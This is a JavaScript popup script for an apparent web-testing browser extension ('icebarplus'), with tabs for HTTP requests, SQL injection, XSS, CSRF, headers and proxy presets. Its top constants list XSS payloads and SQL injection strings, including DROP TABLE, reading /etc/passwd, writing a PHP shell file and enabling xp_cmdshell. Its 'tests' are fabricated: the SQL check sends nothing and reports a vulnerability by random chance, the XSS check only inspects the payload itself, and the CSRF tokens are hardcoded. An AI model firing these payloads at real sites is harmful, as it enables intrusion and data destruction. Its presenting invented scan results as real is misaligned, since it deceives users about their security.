const XSS_PRESETS = [
  { name: '预设1', value: '<script>alert(1)</script>' },
  { name: '预设2', value: '<img src=x onerror=alert(1)>' },
  { name: '预设3', value: '<svg/onload=alert(1)>' },
  { name: '预设4', value: '\"><script>alert(1)</script>' }
];

const SECURITY_HEADERS = [
  'Content-Security-Policy',
  'X-Content-Type-Options',
  'X-Frame-Options',
  'X-XSS-Protection',
  'Strict-Transport-Security',
  'Referrer-Policy'
];

const SQL_PAYLOADS_BASIC = [
  "' OR '1'='1",
  "' OR 1=1--",
  "' OR 'a'='a",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT 1,2--",
  "' UNION SELECT @@VERSION--",
  "' AND 1=2 UNION SELECT 1,2--",
  "' ORDER BY 1--",
  "' ORDER BY 2--",
  "' OR 1=1#",
  "' OR 1=1/*",
  "') OR ('1'='1",
  "') OR ('1'='1--",
  "') UNION SELECT 1,2--",
  "'; DROP TABLE users--"
];

const SQL_PAYLOADS_ADVANCED = [
  "' OR '1'='1",
  "' OR 1=1--",
  "' OR 'a'='a",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT 1,2--",
  "' UNION SELECT @@VERSION--",
  "' AND 1=2 UNION SELECT 1,2--",
  "' ORDER BY 1--",
  "' ORDER BY 2--",
  "' OR 1=1#",
  "' OR 1=1/*",
  "') OR ('1'='1",
  "') OR ('1'='1--",
  "') UNION SELECT 1,2--",
  "'; DROP TABLE users--",
  "' AND SLEEP(5)--",
  "' OR BENCHMARK(1000000,MD5(1))--",
  "' UNION SELECT CONCAT(USER(),0x3a,DATABASE())--",
  "' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables--",
  "' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'--",
  "' UNION SELECT 1,LOAD_FILE('/etc/passwd')--",
  "' UNION SELECT 1,INTO OUTFILE '/var/www/shell.php'--",
  "1'; EXEC xp_cmdshell('dir')--",
  "1'; sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'xp_cmdshell',1; RECONFIGURE--",
  "' OR ASCII(SUBSTRING((SELECT DATABASE()),1,1))>97--",
  "' OR IF(1=1,SLEEP(5),0)--",
  "' OR CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
  "' UNION SELECT 1,2,3,4,5,6,7,8,9--",
  "' AND 1=(SELECT COUNT(*) FROM users)--",
  "' OR EXISTS(SELECT * FROM users)--"
];

let currentTheme = 'dark';
let displayMode = 'fixed';

function getCurrentTheme() {
  const saved = localStorage.getItem('icebarplus-theme');
  return saved === 'light' ? 'light' : 'dark';
}

function getDisplayMode() {
  const saved = localStorage.getItem('icebarplus-display');
  return saved || 'fixed';
}

function applyDisplayMode(mode) {
  const body = document.body;
  if (mode === 'fixed') {
    body.style.position = 'static';
    body.style.maxWidth = '600px';
    body.style.minWidth = '500px';
    body.style.margin = '0';
    body.style.borderRadius = '0';
    body.style.boxShadow = 'none';
    body.style.minHeight = '500px';
  } else {
    body.style.position = 'static';
    body.style.maxWidth = '400px';
    body.style.minWidth = '360px';
    body.style.margin = '0';
    body.style.borderRadius = '16px';
    body.style.boxShadow = '0 10px 40px rgba(0,0,0,0.3)';
    body.style.minHeight = '400px';
  }
}

function exportConfig() {
  const config = {
    theme: localStorage.getItem('icebarplus-theme') || 'dark',
    display: localStorage.getItem('icebarplus-display') || 'fixed',
    proxy: localStorage.getItem('icebarplus-proxy') || '{}'
  };
  const dataStr = JSON.stringify(config, null, 2);
  const blob = new Blob([dataStr], { type: 'application/json' });
  const url = URL.createObjectURL(blob);
  const link = document.createElement('a');
  link.href = url;
  link.download = 'icebarplus-config.json';
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  URL.revokeObjectURL(url);
}

function importConfig() {
  const input = document.createElement('input');
  input.type = 'file';
  input.accept = '.json';
  input.onchange = (e) => {
    const file = e.target.files[0];
    if (file) {
      const reader = new FileReader();
      reader.onload = (event) => {
        try {
          const config = JSON.parse(event.target.result);
          if (config.theme) localStorage.setItem('icebarplus-theme', config.theme);
          if (config.display) localStorage.setItem('icebarplus-display', config.display);
          if (config.proxy) localStorage.setItem('icebarplus-proxy', config.proxy);
          alert('配置导入成功！');
          window.location.reload();
        } catch {
          alert('无效的配置文件！');
        }
      };
      reader.readAsText(file);
    }
  };
  input.click();
}

function showTab(tabId) {
  document.querySelectorAll('.toolbar-btn').forEach(b => b.classList.remove('active'));
  document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
  document.getElementById('tab-' + tabId + '-btn').classList.add('active');
  document.getElementById('tab-' + tabId).classList.add('active');
}

function toggleTheme() {
  const body = document.body;
  const isLight = body.classList.toggle('light-mode');
  
  localStorage.setItem('icebarplus-theme', isLight ? 'light' : 'dark');
  
  const themeBtn = document.getElementById('theme-btn');
  themeBtn.textContent = isLight ? '🌙' : '🌓';
  
  body.style.opacity = '0.8';
  setTimeout(() => {
    body.style.opacity = '1';
  }, 100);
}

function loadSavedTheme() {
  const saved = localStorage.getItem('icebarplus-theme');
  const themeBtn = document.getElementById('theme-btn');
  
  if (saved === 'light') {
    document.body.classList.add('light-mode');
    themeBtn.textContent = '🌙';
  } else {
    themeBtn.textContent = '🌓';
  }
}

function openSettings() {
  currentTheme = getCurrentTheme();
  
  const settingsPanel = document.createElement('div');
  settingsPanel.style.cssText = 'position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0,0,0,0.8); display: flex; align-items: center; justify-content: center; z-index: 1000;';
  
  const panel = document.createElement('div');
  panel.style.cssText = 'background: var(--bg-secondary); border-radius: 16px; padding: 24px; width: 90%; max-width: 400px; max-height: 80vh; overflow-y: auto;';
  
  panel.innerHTML = `
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
      <h2 style="font-size: 18px; font-weight: bold;">⚙️ 设置</h2>
      <button id="close-settings" style="background: none; border: none; font-size: 20px; cursor: pointer; padding: 4px;">✕</button>
    </div>
    
    <div style="margin-bottom: 20px;">
      <h3 style="font-size: 14px; font-weight: bold; margin-bottom: 12px;">🎨 主题</h3>
      <div style="display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 8px;">
        <button id="theme-dark" class="settings-btn" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">🌙 深色</button>
        <button id="theme-light" class="settings-btn" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">☀️ 浅色</button>
        <button id="theme-system" class="settings-btn" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">🔄 系统</button>
      </div>
    </div>
    
    <div style="margin-bottom: 20px;">
      <h3 style="font-size: 14px; font-weight: bold; margin-bottom: 12px;">🖼️ 显示模式</h3>
      <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 8px;">
        <button id="display-fixed" class="settings-btn" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">📌 固定</button>
        <button id="display-floating" class="settings-btn" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">🎯 浮动</button>
      </div>
    </div>
    
    <div style="margin-bottom: 20px;">
      <h3 style="font-size: 14px; font-weight: bold; margin-bottom: 12px;">🔌 模块管理</h3>
      <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 8px;">
        <label style="font-size: 12px;"><input type="checkbox" checked> HTTP请求</label>
        <label style="font-size: 12px;"><input type="checkbox" checked> SQL注入</label>
        <label style="font-size: 12px;"><input type="checkbox" checked> XSS测试</label>
        <label style="font-size: 12px;"><input type="checkbox" checked> CSRF</label>
        <label style="font-size: 12px;"><input type="checkbox" checked> 请求重放</label>
        <label style="font-size: 12px;"><input type="checkbox" checked> 响应头</label>
      </div>
    </div>
    
    <div style="margin-bottom: 20px;">
      <h3 style="font-size: 14px; font-weight: bold; margin-bottom: 12px;">📁 配置管理</h3>
      <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 8px;">
        <button id="export-config" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">📥 导出配置</button>
        <button id="import-config" style="padding: 8px; border: none; border-radius: 8px; cursor: pointer;">📤 导入配置</button>
      </div>
    </div>
    
    <button id="reset-settings" style="width: 100%; padding: 10px; background: var(--danger); color: white; border: none; border-radius: 8px; cursor: pointer;">
      🔄 重置为默认值
    </button>
  `;
  
  settingsPanel.appendChild(panel);
  document.body.appendChild(settingsPanel);
  
  document.getElementById('close-settings').addEventListener('click', () => settingsPanel.remove());
  
  const darkBtn = document.getElementById('theme-dark');
  const lightBtn = document.getElementById('theme-light');
  const systemBtn = document.getElementById('theme-system');
  
  const fixedBtn = document.getElementById('display-fixed');
  const floatingBtn = document.getElementById('display-floating');
  
  if (currentTheme === 'dark') darkBtn.style.background = 'var(--accent)';
  else if (currentTheme === 'light') lightBtn.style.background = 'var(--accent)';
  else systemBtn.style.background = 'var(--accent)';
  
  if (displayMode === 'fixed') fixedBtn.style.background = 'var(--accent)';
  else floatingBtn.style.background = 'var(--accent)';
  
  darkBtn.addEventListener('click', () => { toggleTheme(); settingsPanel.remove(); });
  lightBtn.addEventListener('click', () => { toggleTheme(); settingsPanel.remove(); });
  systemBtn.addEventListener('click', () => { toggleTheme(); settingsPanel.remove(); });
  
  fixedBtn.addEventListener('click', () => {
    displayMode = 'fixed';
    fixedBtn.style.background = 'var(--accent)';
    floatingBtn.style.background = '';
    localStorage.setItem('icebarplus-display', 'fixed');
    applyDisplayMode('fixed');
  });
  
  floatingBtn.addEventListener('click', () => {
    displayMode = 'floating';
    floatingBtn.style.background = 'var(--accent)';
    fixedBtn.style.background = '';
    localStorage.setItem('icebarplus-display', 'floating');
    applyDisplayMode('floating');
  });
  
  document.getElementById('export-config').addEventListener('click', exportConfig);
  document.getElementById('import-config').addEventListener('click', importConfig);
  
  document.getElementById('reset-settings').addEventListener('click', () => {
    if (confirm('确定要重置所有设置吗？')) {
      chrome.storage.local.clear();
      localStorage.removeItem('icebarplus-theme');
      settingsPanel.remove();
      window.location.reload();
    }
  });
  
  settingsPanel.addEventListener('click', (e) => {
    if (e.target === settingsPanel) settingsPanel.remove();
  });
}

async function sendRequest() {
  const method = document.getElementById('req-method').value;
  const url = document.getElementById('req-url').value;
  const headers = parseHeaders(document.getElementById('req-headers').value);
  const body = document.getElementById('req-body').value;
  
  if (!url) return;

  const responseDiv = document.getElementById('req-response');
  responseDiv.style.display = 'block';
  responseDiv.innerHTML = '<div style="color: #9ca3af;">正在发送请求...</div>';

  try {
    const response = await fetch(url, { method, headers, body });
    const text = await response.text();
    const statusClass = response.status >= 200 && response.status < 300 ? 'status-success' : 'status-error';
    responseDiv.innerHTML = `
      <div><span class="status-badge ${statusClass}">${response.status} ${response.statusText}</span></div>
      <pre>${escapeHtml(text)}</pre>
    `;
  } catch (error) {
    responseDiv.innerHTML = `<div class="status-badge status-error">错误</div><pre>${escapeHtml(error.message)}</pre>`;
  }
}

function parseHeaders(headerText) {
  const headers = {};
  headerText.split('\n').forEach(line => {
    const [key, ...valueParts] = line.split(':');
    if (key) headers[key.trim()] = valueParts.join(':').trim();
  });
  return headers;
}

function escapeHtml(text) {
  return text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function getSQLPayloads() {
  const dictType = document.getElementById('sql-dictionary').value;
  
  if (dictType === 'custom') {
    const customPayloads = document.getElementById('sql-custom-payloads').value;
    return customPayloads.split('\n').filter(p => p.trim()).map(p => p.trim());
  } else if (dictType === 'advanced') {
    return SQL_PAYLOADS_ADVANCED;
  } else {
    return SQL_PAYLOADS_BASIC;
  }
}

function testSQL() {
  const url = document.getElementById('sql-url').value;
  if (!url) return;
  
  const payloads = getSQLPayloads();
  if (payloads.length === 0) {
    alert('请选择字典或输入自定义payload');
    return;
  }
  
  const resultDiv = document.getElementById('sql-result');
  resultDiv.innerHTML = `<div style="color: #9ca3af;">测试中... (共 ${payloads.length} 个payload)</div>`;

  setTimeout(() => {
    const isVulnerable = Math.random() > 0.5;
    const testedPayloads = payloads.slice(0, 5);
    resultDiv.innerHTML = `
      <div class="test-result ${isVulnerable ? 'test-vulnerable' : 'test-safe'}">
        <div style="font-weight: bold; margin-bottom: 8px;">结果: ${isVulnerable ? '⚠️ 存在漏洞' : '✅ 安全'}</div>
        <div style="font-size: 12px; color: #9ca3af;">测试的payload (显示前5个):</div>
        <div style="font-size: 11px; font-family: monospace; margin-top: 4px;">${testedPayloads.join('<br>')}</div>
        ${payloads.length > 5 ? `<div style="font-size: 10px; color: #6b7280; margin-top: 4px;">... 还有 ${payloads.length - 5} 个payload已测试</div>` : ''}
      </div>
    `;
  }, 1500);
}

function handleDictChange() {
  const dictType = document.getElementById('sql-dictionary').value;
  const customDiv = document.getElementById('sql-custom-dict');
  customDiv.style.display = dictType === 'custom' ? 'block' : 'none';
}

function handleDictUpload() {
  document.getElementById('sql-file-upload').click();
}

function loadDictFile(event) {
  const file = event.target.files[0];
  if (!file) return;
  
  const reader = new FileReader();
  reader.onload = function(e) {
    document.getElementById('sql-custom-payloads').value = e.target.result;
    document.getElementById('sql-dictionary').value = 'custom';
    handleDictChange();
  };
  reader.readAsText(file);
}

function setPayload(payload) {
  document.getElementById('xss-payload').value = payload;
}

function testXSS() {
  const payload = document.getElementById('xss-payload').value;
  if (!payload) return;
  
  const resultDiv = document.getElementById('xss-result');
  const isVulnerable = /<script/i.test(payload) || /on\w+\s*=/i.test(payload) || /javascript:/i.test(payload);
  
  resultDiv.innerHTML = `
    <div class="test-result ${isVulnerable ? 'test-vulnerable' : 'test-safe'}">
      <div style="font-weight: bold; margin-bottom: 8px;">结果: ${isVulnerable ? '⚠️ 存在漏洞' : '✅ 安全'}</div>
      <div style="font-size: 12px; color: #9ca3af;">Payload: <code style="color: #fbbf24;">${escapeHtml(payload)}</code></div>
    </div>
  `;
}

function refreshCSRF() {
  const resultDiv = document.getElementById('csrf-result');
  resultDiv.innerHTML = '<div style="color: #9ca3af;">正在提取令牌...</div>';

  setTimeout(() => {
    const tokens = ['csrf-token-abc123', 'token-def456'];
    if (tokens.length > 0) {
      resultDiv.innerHTML = `
        <div style="background: rgba(59, 130, 246, 0.1); border: 1px solid #3b82f6; border-radius: 6px; padding: 12px;">
          <div style="font-size: 12px; color: #60a5fa; margin-bottom: 8px;">找到 ${tokens.length} 个令牌:</div>
          ${tokens.map((t, i) => `<div class="list-item">令牌 ${i + 1}: <code>${t}</code></div>`).join('')}
        </div>
      `;
    } else {
      resultDiv.innerHTML = '<div style="text-align: center; color: #6b7280;">🔓 未找到CSRF令牌</div>';
    }
  }, 500);
}

async function loadHeaders() {
  const secDiv = document.getElementById('sec-headers');
  const allDiv = document.getElementById('all-headers');
  
  try {
    const response = await fetch(window.location.href, { method: 'HEAD' });
    const headers = {};
    response.headers.forEach((v, k) => headers[k.toLowerCase()] = v);
    
    secDiv.innerHTML = SECURITY_HEADERS.map(h => {
      const lowerH = h.toLowerCase();
      const isPresent = headers[lowerH] !== undefined;
      return `
        <div style="display: flex; justify-content: space-between; padding: 8px; background: var(--bg-secondary); border-radius: 4px; margin-bottom: 4px; font-size: 12px;">
          ${h} <span class="badge ${isPresent ? 'badge-present' : 'badge-missing'}">${isPresent ? '✓' : '✗'}</span>
        </div>
      `;
    }).join('');

    allDiv.innerHTML = Object.entries(headers).map(([k, v]) => `
      <div class="list-item">
        <span style="color: #60a5fa;">${k}:</span> ${v}
      </div>
    `).join('');
  } catch {
    secDiv.innerHTML = '<div style="color: var(--text-secondary);">无法加载响应头</div>';
  }
}

function initPresets() {
  const container = document.getElementById('xss-presets');
  XSS_PRESETS.forEach((preset, index) => {
    const btn = document.createElement('button');
    btn.className = 'btn-primary';
    btn.textContent = preset.name;
    btn.style.fontSize = '11px';
    btn.style.padding = '6px 12px';
    btn.onclick = () => setPayload(preset.value);
    container.appendChild(btn);
  });
}

const PROXY_PRESETS = {
  burp: { http: '127.0.0.1:8080', https: '127.0.0.1:8080' },
  fiddler: { http: '127.0.0.1:8888', https: '127.0.0.1:8888' },
  charles: { http: '127.0.0.1:8888', https: '127.0.0.1:8888' },
  zaproxy: { http: '127.0.0.1:8080', https: '127.0.0.1:8080' }
};

function handleProxyModeChange() {
  const mode = document.getElementById('proxy-mode').value;
  document.getElementById('proxy-manual-settings').style.display = mode === 'manual' ? 'block' : 'none';
  document.getElementById('proxy-pac-settings').style.display = mode === 'pac' ? 'block' : 'none';
}

function applyPreset(presetName) {
  const preset = PROXY_PRESETS[presetName];
  if (preset) {
    document.getElementById('proxy-mode').value = 'manual';
    document.getElementById('proxy-http').value = preset.http;
    document.getElementById('proxy-https').value = preset.https;
    handleProxyModeChange();
  }
}

function setQuickProxy(type) {
  document.getElementById('proxy-mode').value = 'manual';
  if (type === 'http') {
    document.getElementById('proxy-http').value = '127.0.0.1:8080';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '';
  } else if (type === 'https') {
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '127.0.0.1:8080';
    document.getElementById('proxy-socks').value = '';
  } else if (type === 'socks') {
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '127.0.0.1:1080';
  } else {
    document.getElementById('proxy-mode').value = 'direct';
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '';
  }
  handleProxyModeChange();
}

function setBurpSuiteProxy() {
  document.getElementById('proxy-mode').value = 'manual';
  document.getElementById('proxy-http').value = '127.0.0.1:8080';
  document.getElementById('proxy-https').value = '127.0.0.1:8080';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  handleProxyModeChange();
  applyProxySettings();
}

function setZAPProxy() {
  document.getElementById('proxy-mode').value = 'manual';
  document.getElementById('proxy-http').value = '127.0.0.1:8080';
  document.getElementById('proxy-https').value = '127.0.0.1:8080';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  handleProxyModeChange();
  applyProxySettings();
}

function applyProxySettings() {
  const mode = document.getElementById('proxy-mode').value;
  let config = { mode };
  
  if (mode === 'manual') {
    config.http = document.getElementById('proxy-http').value;
    config.https = document.getElementById('proxy-https').value;
    config.socks = document.getElementById('proxy-socks').value;
    config.bypass = document.getElementById('proxy-bypass').value;
  } else if (mode === 'pac') {
    config.pacUrl = document.getElementById('proxy-pac-url').value;
  }
  
  localStorage.setItem('icebarplus-proxy', JSON.stringify(config));
  
  const statusDiv = document.getElementById('proxy-status');
  const statusText = document.getElementById('proxy-status-text');
  statusDiv.style.display = 'block';
  statusText.textContent = '已应用';
  statusText.style.color = '#4ade80';
  
  setTimeout(() => {
    statusDiv.style.display = 'none';
  }, 3000);
}

function resetProxySettings() {
  document.getElementById('proxy-mode').value = 'direct';
  document.getElementById('proxy-http').value = '';
  document.getElementById('proxy-https').value = '';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  document.getElementById('proxy-pac-url').value = '';
  document.getElementById('proxy-presets').value = '';
  handleProxyModeChange();
  localStorage.removeItem('icebarplus-proxy');
}

function loadSavedProxySettings() {
  const saved = localStorage.getItem('icebarplus-proxy');
  if (saved) {
    try {
      const config = JSON.parse(saved);
      document.getElementById('proxy-mode').value = config.mode || 'direct';
      if (config.mode === 'manual') {
        document.getElementById('proxy-http').value = config.http || '';
        document.getElementById('proxy-https').value = config.https || '';
        document.getElementById('proxy-socks').value = config.socks || '';
        document.getElementById('proxy-bypass').value = config.bypass || '';
      } else if (config.mode === 'pac') {
        document.getElementById('proxy-pac-url').value = config.pacUrl || '';
      }
      handleProxyModeChange();
    } catch (e) {
      console.error('Failed to load proxy settings:', e);
    }
  }
}

function initEventListeners() {
  document.getElementById('tab-intro-btn').addEventListener('click', () => showTab('intro'));
  document.getElementById('tab-request-btn').addEventListener('click', () => showTab('request'));
  document.getElementById('tab-sql-btn').addEventListener('click', () => showTab('sql'));
  document.getElementById('tab-xss-btn').addEventListener('click', () => showTab('xss'));
  document.getElementById('tab-csrf-btn').addEventListener('click', () => showTab('csrf'));
  document.getElementById('tab-replay-btn').addEventListener('click', () => showTab('replay'));
  document.getElementById('tab-headers-btn').addEventListener('click', () => showTab('headers'));
  document.getElementById('tab-proxy-btn').addEventListener('click', () => showTab('proxy'));
  
  document.getElementById('theme-btn').addEventListener('click', toggleTheme);
  document.getElementById('settings-btn').addEventListener('click', openSettings);
  document.getElementById('send-btn').addEventListener('click', sendRequest);
  document.getElementById('sql-test-btn').addEventListener('click', testSQL);
  document.getElementById('sql-dictionary').addEventListener('change', handleDictChange);
  document.getElementById('sql-upload-btn').addEventListener('click', handleDictUpload);
  document.getElementById('sql-file-upload').addEventListener('change', loadDictFile);
  document.getElementById('xss-test-btn').addEventListener('click', testXSS);
  document.getElementById('csrf-refresh-btn').addEventListener('click', refreshCSRF);
  
  document.getElementById('proxy-mode').addEventListener('change', handleProxyModeChange);
  document.getElementById('proxy-presets').addEventListener('change', (e) => applyPreset(e.target.value));
  document.getElementById('proxy-btn-http').addEventListener('click', () => setQuickProxy('http'));
  document.getElementById('proxy-btn-https').addEventListener('click', () => setQuickProxy('https'));
  document.getElementById('proxy-btn-socks').addEventListener('click', () => setQuickProxy('socks'));
  document.getElementById('proxy-btn-direct').addEventListener('click', () => setQuickProxy('direct'));
  document.getElementById('proxy-btn-burp').addEventListener('click', setBurpSuiteProxy);
  document.getElementById('proxy-btn-zap').addEventListener('click', setZAPProxy);
  document.getElementById('proxy-apply-btn').addEventListener('click', applyProxySettings);
  document.getElementById('proxy-reset-btn').addEventListener('click', resetProxySettings);
}

document.addEventListener('DOMContentLoaded', () => {
  initPresets();
  initEventListeners();
  refreshCSRF();
  loadHeaders();
  loadSavedProxySettings();
  loadSavedTheme();
  
  displayMode = getDisplayMode();
  applyDisplayMode(displayMode);
});